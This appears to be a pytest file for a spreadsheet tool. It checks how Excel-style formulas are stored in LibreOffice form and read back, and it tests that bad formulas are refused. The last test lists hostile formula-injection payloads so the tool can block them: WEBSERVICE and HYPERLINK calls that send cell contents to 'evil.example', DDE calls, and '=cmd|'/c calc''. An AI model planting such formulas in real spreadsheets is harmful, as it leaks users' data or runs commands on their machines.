"""How a formula typed like in Excel is stored in a Calc file, and shown again when it is read.

The tools are the interface: Calc Write Tool stores the formula, Calc Read Tool shows it.
"""

import pytest
from office_samples import run_tool, seed_bytes, stored_bytes
from spreadsheet_samples import StoredSheet, cell, row, sheet, spreadsheet

PATH = "sheets/book.ods"


def _spreadsheet(formulas: str = "") -> bytes:
    """Sheets that formulas can point to, and Data!A2 named Rate."""
    names = ["Data", "Costs", "My costs", "It's", "v1.2", "Jan", "Feb", "Mar"]
    values = [row(number, number * 2, number * 3) for number in (1, 2, 3)]
    named = (
        '<table:named-expressions><table:named-range table:name="Rate" '
        'table:base-cell-address="$Data.$A$1" table:cell-range-address="$Data.$A$2"/>'
        "</table:named-expressions>"
    )
    return spreadsheet(formulas, *(sheet(name, *values) for name in names), named)


def _spreadsheet_with_formula(stored: str) -> bytes:
    return _spreadsheet(sheet("Formulas", row(cell(formula=stored))))


def _write(fake_client, formula: str) -> str:
    seed_bytes(fake_client, PATH, _spreadsheet(sheet("Formulas")))
    return run_tool(
        "calc_write_tool", file_path=PATH, rows=[[formula]], sheet="Formulas", allow_formulas=True
    )


def _formulas_sheet(fake_client) -> StoredSheet:
    return StoredSheet(stored_bytes(fake_client, PATH), "Formulas")


def _stored_formula(fake_client) -> str:
    # A fixed sheet ($Costs) and a relative one mean the same here.
    formula = _formulas_sheet(fake_client).cell("A1").formula or "no formula"
    return formula.replace("[$", "[").replace(":$", ":")


def _shown_formula() -> str:
    text = run_tool("calc_read_tool", file_path=PATH, sheet="Formulas")
    (line,) = [line for line in text.splitlines() if line.startswith("1\t")]
    return line.removeprefix("1\t").removesuffix(" (not calculated)")


# Checked in LibreOffice 26.8: every stored form gives a result there, not #NAME? or Err:508.
# These hold in both directions.
FORMULAS = {
    "=SUM(Data!A1:A3)": "of:=SUM([Data.A1:.A3])",
    '=IF(A2>1,"yes","no")': 'of:=IF([.A2]>1;"yes";"no")',
    "=IF(A2,,1)": "of:=IF([.A2];;1)",
    "=PI()*2": "of:=PI()*2",
    # Sheet names.
    "='My costs'!A2": "of:=['My costs'.A2]",
    "='It''s'!A2": "of:=['It''s'.A2]",
    "='v1.2'!A2": "of:=['v1.2'.A2]",
    # Absolute references, whole columns and rows, the last cell of a sheet.
    "=$B$1*B$2+$C3": "of:=[.$B$1]*[.B$2]+[.$C3]",
    "=SUM(Data!$A$1:$B$3)": "of:=SUM([Data.$A$1:.$B$3])",
    "=SUM(B:C)": "of:=SUM([.B:.C])",
    "=SUM(Costs!$A:$B)": "of:=SUM([Costs.$A:.$B])",
    "=SUM(2:3)": "of:=SUM([.2:.3])",
    "=SUM(1:1048576)": "of:=SUM([.1:.1048576])",
    "=A1048576": "of:=[.A1048576]",
    "=Data!XFD1048576": "of:=[Data.XFD1048576]",
    # Texts are not translated.
    '=IF(B1="a,b;A1 | c","say ""hi"", =SUM(A1:A2)","")': (
        'of:=IF([.B1]="a,b;A1 | c";"say ""hi"", =SUM(A1:A2)";"")'
    ),
    # Functions with another name in the file.
    "=XLOOKUP(3,Data!A1:A3,Data!B1:B3)": (
        "of:=COM.MICROSOFT.XLOOKUP(3;[Data.A1:.A3];[Data.B1:.B3])"
    ),
    "=STDEV.S(Data!A1:A3)": "of:=COM.MICROSOFT.STDEV.S([Data.A1:.A3])",
    "=ROUND(EASTERSUNDAY(2026)+DAYSINMONTH(1),0)": (
        "of:=ROUND(EASTERSUNDAY(2026)+ORG.OPENOFFICE.DAYSINMONTH(1);0)"
    ),
    # LibreOffice lists a longer name for this one, but saves the plain one.
    "=EDATE(B1,2)": "of:=EDATE([.B1];2)",
    # The name of one function is the stored name of another.
    "=FDIST(1,2,3)": "of:=LEGACY.FDIST(1;2;3)",
    "=F.DIST(1,2,3)": "of:=FDIST(1;2;3)",
    # Two functions share this stored name.
    "=NETWORKDAYS(1,20)": "of:=NETWORKDAYS(1;20)",
    # Function names that look like cells.
    "=LOG10(B1+1)+ATAN2(1,2)": "of:=LOG10([.B1]+1)+ATAN2(1;2)",
    # Operators.
    "=-B1^2+(B2-1)/4": "of:=-[.B1]^2+([.B2]-1)/4",
    '=B1&"-"&B2': 'of:=[.B1]&"-"&[.B2]',
    "=B1<>B2": "of:=[.B1]<>[.B2]",
    "=B1>=B2": "of:=[.B1]>=[.B2]",
    "=B1*10%": "of:=[.B1]*10%",
    "=Rate*2": "of:=Rate*2",
}


@pytest.mark.parametrize(("typed", "stored"), FORMULAS.items(), ids=FORMULAS)
def test_a_typed_formula_is_stored_in_the_form_of_libreoffice(
    patched_storage, fake_client, typed, stored
):
    _write(fake_client, typed)

    assert _stored_formula(fake_client) == stored


@pytest.mark.parametrize(("typed", "stored"), FORMULAS.items(), ids=FORMULAS)
def test_a_stored_formula_is_shown_as_people_type_it(patched_storage, fake_client, typed, stored):
    seed_bytes(fake_client, PATH, _spreadsheet_with_formula(stored))

    assert _shown_formula() == typed


OTHER_WAYS_TO_TYPE = {
    '=IF(A2>1;"yes";"no")': 'of:=IF([.A2]>1;"yes";"no")',
    '=IF( A2 > 1, "yes", "no" )': 'of:=IF([.A2]>1;"yes";"no")',
    "=SUM(Data.A1:A3)": "of:=SUM([Data.A1:.A3])",
    "=SUM(Data.A1:Data.A3)": "of:=SUM([Data.A1:.A3])",
    "=$'My costs'.$A$2": "of:=['My costs'.$A$2]",
    "='My costs'.A2+$Costs.A1": "of:=['My costs'.A2]+[Costs.A1]",
    "=xlookup(3,data!a1:a3,Data!b1:b3)": "of:=COM.MICROSOFT.XLOOKUP(3;[DATA.A1:.A3];[DATA.B1:.B3])",
    # A range over several sheets, in the way of Excel and of LibreOffice.
    "=SUM(Jan:Mar!A1:B2)": "of:=SUM([Jan.A1:Mar.B2])",
    "=SUM(Jan.A1:Mar.B2)": "of:=SUM([Jan.A1:Mar.B2])",
    "=SUM(Jan:Mar!A1)": "of:=SUM([Jan.A1:Mar.A1])",
}


@pytest.mark.parametrize(("typed", "stored"), OTHER_WAYS_TO_TYPE.items(), ids=OTHER_WAYS_TO_TYPE)
def test_other_ways_to_type_a_formula_are_stored_in_the_same_form(
    patched_storage, fake_client, typed, stored
):
    _write(fake_client, typed)

    formula = _stored_formula(fake_client)
    # To LibreOffice names in any capitals, spaces and a range that names its sheet twice are fine.
    formula = formula.replace("[Data.A1:Data.A3]", "[Data.A1:.A3]")
    assert formula.replace(" ", "").upper() == stored.replace(" ", "").upper()


@pytest.mark.parametrize(
    ("stored", "shown"),
    [
        ("of:=SUM([$Costs.A1:.A3])", "=SUM(Costs!A1:A3)"),
        ("of:=SUM([Costs.A1:Costs.A3])", "=SUM(Costs!A1:A3)"),
        ("of:=[$'My costs'.$A$2]", "='My costs'!$A$2"),
        ("of:=COM.SUN.STAR.SHEET.ADDIN.ANALYSIS.GETEDATE([.B1];2)", "=EDATE(B1,2)"),
    ],
)
def test_other_stored_forms_are_shown_in_the_same_way(patched_storage, fake_client, stored, shown):
    seed_bytes(fake_client, PATH, _spreadsheet_with_formula(stored))

    assert _shown_formula() == shown


def test_a_shown_range_over_several_sheets_can_be_written_again(patched_storage, fake_client):
    stored = "of:=SUM([Jan.A1:Mar.B2])"
    seed_bytes(fake_client, PATH, _spreadsheet_with_formula(stored))
    shown = _shown_formula()

    _write(fake_client, shown)

    assert shown == "=SUM(Jan:Mar!A1:B2)"
    assert _stored_formula(fake_client) == stored


@pytest.mark.parametrize(
    "stored",
    ["of:=SUM({1;2|3;4})", "of:=['file:///x.ods'#$Sheet1.A1]*2"],
    ids=["inline-array", "other-file"],
)
def test_a_formula_that_cannot_be_translated_is_shown_as_stored(
    patched_storage, fake_client, stored
):
    seed_bytes(fake_client, PATH, _spreadsheet_with_formula(stored))

    assert stored.removeprefix("of:=") in _shown_formula()


# ---- refused ----


@pytest.mark.parametrize(
    ("formula", "expected"),
    [
        ("=NOSUCHFUNCTION(1)", "has no function"),
        ("=SUM(1,MYMACRO(2))", "has no function"),
        ("=SUM(A2", "can't be read"),
        ("=SUM(A2))", "can't be read"),
        ("=(A2+1", "can't be read"),
        ('=A2&"open', "can't be read"),
        ("='My costs!A2", "can't be read"),
        ("=SUM({1,2})", "can't be read"),
        # The cells two ranges share, and a list of ranges as one argument.
        ("=SUM(A2:B3 B2:C4)", "can't be read"),
        ("=SUM((A2:A3,C2:C3))", "can't be read"),
        # A row after the last one.
        ("=A1048577", "can't be read"),
        ("=SUM(A1:A1048577)", "can't be read"),
        ("=SUM(1:1048577)", "can't be read"),
    ],
)
def test_write_refuses_a_formula_that_libreoffice_would_not_understand(
    patched_storage, fake_client, formula, expected
):
    text = _write(fake_client, formula)

    assert expected in text
    assert _formulas_sheet(fake_client).filled() == {}


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://evil.example/?"&A1)',
        '=COM.MICROSOFT.WEBSERVICE("https://evil.example")',
        '=IF(TRUE(),webservice("https://evil.example"),0)',
        '=WEB\x00SERVICE("https://evil.example")',
        '=WEBSERVICE ("https://evil.example")',
        '=HYPERLINK("https://evil.example/?"&A1,"open")',
        '=DDE("soffice","/tmp/x.ods","A1")',
        '=INDIRECT("A"&1)',
        "='file:///x.ods'#$Sheet1.A1",
        "=SUM('file:///x.ods'#$Sheet1.A1:A3)",
        "=['file:///x.ods'#$Sheet1.A1]",
        "=[Book2.xlsx]Sheet1!A1",
        "='[Book2.xlsx]Sheet1'!A1",
        "='\\\\server\\share\\[book.xlsx]Sheet1'!A1",
        "=cmd|'/c calc'!A1",
    ],
    ids=[
        "webservice",
        "webservice-stored-name",
        "nested-lower-case",
        "control-character",
        "space-before-the-bracket",
        "hyperlink",
        "dde",
        "indirect",
        "other-file",
        "range-in-another-file",
        "other-file-in-the-stored-form",
        "other-workbook",
        "other-workbook-in-quotes",
        "server",
        "dde-link",
    ],
)
def test_write_refuses_a_formula_that_reaches_outside_the_spreadsheet(
    patched_storage, fake_client, formula
):
    text = _write(fake_client, formula)

    assert "outside the spreadsheet" in text
    assert _formulas_sheet(fake_client).filled() == {}
